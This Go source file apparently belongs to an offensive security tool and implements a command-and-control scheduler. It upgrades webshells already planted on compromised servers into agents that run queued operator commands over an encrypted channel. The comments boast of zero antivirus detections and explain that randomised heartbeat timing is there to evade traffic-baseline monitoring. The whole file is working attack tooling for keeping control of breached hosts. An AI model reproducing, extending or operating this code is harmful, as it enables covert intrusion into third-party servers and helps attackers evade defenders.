package server

import (
	"context"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"math"
	"strings"
	"sync"
	"time"

	"github.com/Domren/jingwei/db"
	"github.com/Domren/jingwei/scanner"
)

// C2：把已落地的 webshell 升级成可编排的 agent。
//
// 传输复用 v2 加密通道的 E（exec）操作，壳模板一个字节都不改——免杀成果
// （河马 0 检出）不会因为启用 C2 而回退。代价是 C2 能力受限于 webshell 已有的
// 命令执行能力，没有独立进程、不抗 webshell 文件被删。

const (
	// c2BeatTimeout 单次心跳/任务的超时。
	c2BeatTimeout = 30 * time.Second
	// c2OfflineAfter 连续失败多少次后判定离线。
	c2OfflineAfter = 3
	// c2TaskTimeout 单条任务的执行超时。
	c2TaskTimeout = 120 * time.Second
)

// c2Scheduler 负责所有 agent 的心跳与任务派发。
type c2Scheduler struct {
	mu      sync.Mutex
	running map[int64]context.CancelFunc
	// db 由调用方注入，调度器不自己拿连接。
	db *db.DB
	// server 提供 shellPayloadFor（从库里的 webshell 记录还原 payload）。
	server *Server
}

var c2Sched = &c2Scheduler{running: map[int64]context.CancelFunc{}}

// jitteredDelay 在 base 上叠加 ±percent% 的随机抖动，让心跳时刻不可预测。
// 固定间隔的周期性回连在流量侧非常显眼（设备按「固定周期」就能建基线）。
func jitteredDelay(base time.Duration, percent int) time.Duration {
	if base <= 0 {
		base = 60 * time.Second
	}
	if percent <= 0 {
		return base
	}
	if percent > 90 {
		percent = 90
	}
	// 在 [-percent%, +percent%] 内取一个偏移比例。
	var b [8]byte
	if _, err := rand.Read(b[:]); err != nil {
		return base
	}
	n := binary.BigEndian.Uint64(b[:])
	// 把 uint64 映射到 [0,1)。
	unit := float64(n) / float64(^uint64(0))
	offset := (unit*2 - 1) * (float64(percent) / 100.0)
	out := time.Duration(float64(base) * (1 + offset))
	if out < time.Second {
		return time.Second
	}
	return out
}

// start 为一个 agent 起调度循环。重复调用会先停掉旧的。
// db 或 server 缺失时直接返回：调度循环第一步就要查库拿 agent，
// nil 会直接 panic（测试用 nil db 启动时踩到过）。
func (s *c2Scheduler) start(ctx context.Context, agentID int64, d *db.DB) {
	s.mu.Lock()
	if cancel, ok := s.running[agentID]; ok {
		cancel()
	}
	if d == nil || s.server == nil {
		delete(s.running, agentID)
		s.mu.Unlock()
		return
	}
	loopCtx, cancel := context.WithCancel(ctx)
	s.running[agentID] = cancel
	s.db = d
	s.mu.Unlock()

	go s.loop(loopCtx, agentID)
}

// stop 停掉一个 agent 的调度循环。
func (s *c2Scheduler) stop(agentID int64) {
	s.mu.Lock()
	cancel, ok := s.running[agentID]
	delete(s.running, agentID)
	s.mu.Unlock()
	if ok {
		cancel()
	}
}

func (s *c2Scheduler) isRunning(agentID int64) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	_, ok := s.running[agentID]
	return ok
}

// loop 是单个 agent 的心跳循环：醒来 → 取任务 → 执行 → 睡到下一次。
// db 与 srv 在启动时捕获成局部变量：循环期间全局字段可能被别的 agent 覆盖，
// 而这里要的是「这个循环自己那份」。
func (s *c2Scheduler) loop(ctx context.Context, agentID int64) {
	s.mu.Lock()
	pg, srv := s.db, s.server
	s.mu.Unlock()
	if pg == nil || srv == nil {
		return
	}
	for {
		agent, err := pg.GetC2Agent(agentID)
		if err != nil || agent == nil {
			// agent 被删或库出错：退出循环，由 API 侧重新拉起。
			return
		}
		if agent.Status == db.C2AgentPaused {
			// 暂停态：只睡不做，等配置变更。
			if !c2SleepCtx(ctx, time.Minute) {
				return
			}
			continue
		}

		s.beatOnce(ctx, pg, srv, agent)

		delay := jitteredDelay(time.Duration(agent.SleepSeconds)*time.Second, agent.JitterPercent)
		if !c2SleepCtx(ctx, delay) {
			return
		}
	}
}

// c2SleepCtx 睡 d 秒，ctx 被取消时立刻返回 false（注意与 engine.go 的 sleepCtx 语义相反）。
func c2SleepCtx(ctx context.Context, d time.Duration) bool {
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-t.C:
		return true
	}
}

// beatOnce 做一次心跳：有任务先跑任务，否则只探活。
// db 与 srv 由调用方显式传入：全局调度器的字段可能因进程重启而为空
// （容器重启后 run 接口直接打到空指针过），依赖隐式状态在这里代价太高。
func (s *c2Scheduler) beatOnce(ctx context.Context, pg *db.DB, srv *Server, agent *db.C2Agent) {
	if pg == nil || srv == nil || agent == nil {
		return
	}
	shell, err := pg.GetWebshell(agent.WebshellID)
	if err != nil || shell == nil {
		_ = pg.RecordC2Heartbeat(agent.ID, false, 0, "webshell 记录不存在")
		return
	}
	payload, err := srv.shellPayloadFor(shell)
	if err != nil {
		_ = pg.RecordC2Heartbeat(agent.ID, false, 0, err.Error())
		return
	}

	start := time.Now()
	// 先取任务：没有任务才做纯探活，避免一次心跳打两个包。
	task, terr := pg.ClaimC2Task(agent.ID)
	if terr != nil {
		_ = pg.RecordC2Heartbeat(agent.ID, false, 0, terr.Error())
		return
	}

	if task != nil {
		s.runTask(ctx, pg, agent, shell, payload, task)
		latency := int(time.Since(start).Milliseconds())
		_ = pg.RecordC2Heartbeat(agent.ID, true, latency, "")
		return
	}

	// 纯心跳：ping 一次确认存活。
	beatCtx, cancel := context.WithTimeout(ctx, c2BeatTimeout)
	defer cancel()
	client := scanner.NewDeepClient(c2BeatTimeout)
	alive, note := scanner.CheckShellAlive(beatCtx, client, shell.URL, payload)
	latency := int(time.Since(start).Milliseconds())
	if !alive {
		_ = pg.RecordC2Heartbeat(agent.ID, false, latency, note)
		s.maybeOffline(pg, agent.ID)
		return
	}
	_ = pg.RecordC2Heartbeat(agent.ID, true, latency, "")
}

// runTask 执行一条任务并落结果。
func (s *c2Scheduler) runTask(ctx context.Context, pg *db.DB, agent *db.C2Agent, shell *db.Webshell, payload scanner.ShellPayload, task *db.C2Task) {
	taskCtx, cancel := context.WithTimeout(ctx, c2TaskTimeout)
	defer cancel()

	client := scanner.NewDeepClient(c2TaskTimeout)
	start := time.Now()
	out, err := scanner.RunShellCommand(taskCtx, client, shell.URL, payload, task.Command)
	duration := int(time.Since(start).Milliseconds())

	if err != nil {
		_, _ = pg.FinishC2Task(task.ID, db.C2TaskFailed, out, -1, duration, err.Error())
		_ = pg.RecordC2Heartbeat(agent.ID, false, duration, err.Error())
		s.maybeOffline(pg, agent.ID)
		return
	}
	_, _ = pg.FinishC2Task(task.ID, db.C2TaskDone, out, 0, duration, "")
}

// maybeOffline 连续失败够多次就置离线。
func (s *c2Scheduler) maybeOffline(pg *db.DB, agentID int64) {
	if pg == nil {
		return
	}
	agent, err := pg.GetC2Agent(agentID)
	if err != nil || agent == nil {
		return
	}
	if agent.FailedBeats+1 >= c2OfflineAfter {
		_ = pg.MarkC2AgentOffline(agentID)
	}
}

// setServer 注入 Server 引用（shellPayloadFor 需要它）。
func (s *c2Scheduler) setServer(srv *Server) {
	s.mu.Lock()
	s.server = srv
	s.mu.Unlock()
}

// C2CreateAgentInput 是注册 agent 的入参。
type C2CreateAgentInput struct {
	WebshellID    int64  `json:"webshell_id"`
	Name          string `json:"name"`
	SleepSeconds  int    `json:"sleep_seconds"`
	JitterPercent int    `json:"jitter_percent"`
}

// c2ValidateAgentInput 校验注册入参。
func c2ValidateAgentInput(in *C2CreateAgentInput) error {
	if in.WebshellID <= 0 {
		return errors.New("webshell_id 必填")
	}
	if in.SleepSeconds < 0 || in.SleepSeconds > 86400 {
		return errors.New("sleep_seconds 必须在 0-86400 之间")
	}
	if in.JitterPercent < 0 || in.JitterPercent > 90 {
		return errors.New("jitter_percent 必须在 0-90 之间")
	}
	return nil
}

// c2ShellReady 确认 webshell 可以作为 agent 起点：必须 v2、有地址、没被拦截。
func c2ShellReady(pg *db.DB, shellID int64) (*db.Webshell, error) {
	shell, err := pg.GetWebshell(shellID)
	if err != nil {
		return nil, errors.New("webshell 不存在")
	}
	if shell == nil {
		return nil, errors.New("webshell 不存在")
	}
	if !strings.EqualFold(shell.Protocol, scanner.ShellProtocolV2) {
		return nil, errors.New("C2 仅支持加密 v2 webshell；旧版口令壳请重新投放 v2 载荷")
	}
	if strings.TrimSpace(shell.URL) == "" {
		return nil, errors.New("该 webshell 没有可用地址")
	}
	if reason, allowed := shellAllowed(pg, shell.URL); !allowed {
		return nil, errors.New("webshell 地址命中资产拦截规则，已拒绝：" + reason)
	}
	return shell, nil
}

// c2Percentile 供前端展示心跳延迟分布时用；保留给后续统计。
func c2Percentile(values []int, p float64) int {
	if len(values) == 0 {
		return 0
	}
	if p <= 0 {
		p = 0
	}
	if p > 1 {
		p = 1
	}
	idx := int(math.Ceil(p*float64(len(values)))) - 1
	if idx < 0 {
		idx = 0
	}
	if idx >= len(values) {
		idx = len(values) - 1
	}
	return values[idx]
}
